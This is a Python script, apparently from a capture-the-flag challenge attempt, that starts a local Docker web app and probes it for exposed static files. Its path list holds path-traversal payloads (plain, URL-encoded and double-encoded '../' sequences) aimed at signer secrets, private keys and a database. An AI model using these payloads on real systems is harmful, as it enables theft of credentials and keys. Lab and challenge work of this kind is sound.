#!/usr/bin/env python3
import http.client
import json
import os
from pathlib import Path
import shutil
import socket
import subprocess
import time


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "static_file_exposure_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex05-static-exposure"
WEB_PORT = 18115


def free_port(port):
    with socket.socket() as s:
        return s.connect_ex(("127.0.0.1", port)) != 0


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    (RUNTIME / "uploads" / "reader" / "probe.png").parent.mkdir(parents=True, exist_ok=True)
    (RUNTIME / "uploads" / "reader" / "probe.png").write_bytes(b"CODEx-UPLOAD-PROBE\n")
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def start_web():
    subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    sh = "set -euo pipefail; chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms; gosu whcms /app/bin/whcms-web"
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{WEB_PORT}:3000",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "web.stdout").open("wb"), stderr=(OUT / "web.stderr").open("wb"))


def request(path):
    conn = http.client.HTTPConnection("127.0.0.1", WEB_PORT, timeout=5)
    conn.request("GET", path, headers={"User-Agent": "codex-static-exposure/1.0"})
    resp = conn.getresponse()
    data = resp.read()
    conn.close()
    return {
        "path": path,
        "status": resp.status,
        "headers": {k.lower(): v for k, v in resp.getheaders()},
        "body_head": data[:500].decode("utf-8", "replace"),
        "body_hex_head": data[:80].hex(),
    }


def wait_ready():
    for _ in range(80):
        try:
            if request("/")["status"] in (200, 302):
                return True
        except Exception:
            pass
        time.sleep(0.25)
    return False


def main():
    if not free_port(WEB_PORT):
        raise SystemExit("chosen local port already in use")
    reset_runtime()
    proc = start_web()
    paths = [
        "/admin-note.txt",
        "/data/admin-note.txt",
        "/data/whcms.sqlite",
        "/config/uov_meta.json",
        "/config/uov_public.bin",
        "/run/signer_secret",
        "/run/uov_private.json",
        "/logs/uov-selftest.log",
        "/uploads/reader/probe.png",
        "/assets/../admin-note.txt",
        "/assets/%2e%2e/admin-note.txt",
        "/assets/%2e%2e/data/admin-note.txt",
        "/assets/%2e%2e%2fdata%2fadmin-note.txt",
        "/assets/..%2f..%2frun%2fsigner_secret",
        "/assets/%252e%252e%252fdata%252fadmin-note.txt",
        "/public-key",
        "/public-key/../run/signer_secret",
        "/public-key%2f..%2frun%2fsigner_secret",
    ]
    result = {"paths": []}
    try:
        if not wait_ready():
            raise RuntimeError("web not ready")
        for path in paths:
            result["paths"].append(request(path))
    finally:
        subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if proc.poll() is None:
            proc.kill()
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    interesting = [
        r for r in result["paths"]
        if r["status"] == 200 and (
            "whale account" in r["body_head"]
            or "CODEx-UPLOAD-PROBE" in r["body_head"]
            or "selftest:" in r["body_head"]
            or "private" in r["body_head"].lower()
            or r["path"] == "/public-key"
        )
    ]
    summary = {
        "count": len(result["paths"]),
        "status_counts": {str(s): sum(1 for r in result["paths"] if r["status"] == s) for s in sorted({r["status"] for r in result["paths"]})},
        "interesting": [{"path": r["path"], "status": r["status"], "body_head": r["body_head"][:180]} for r in interesting],
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
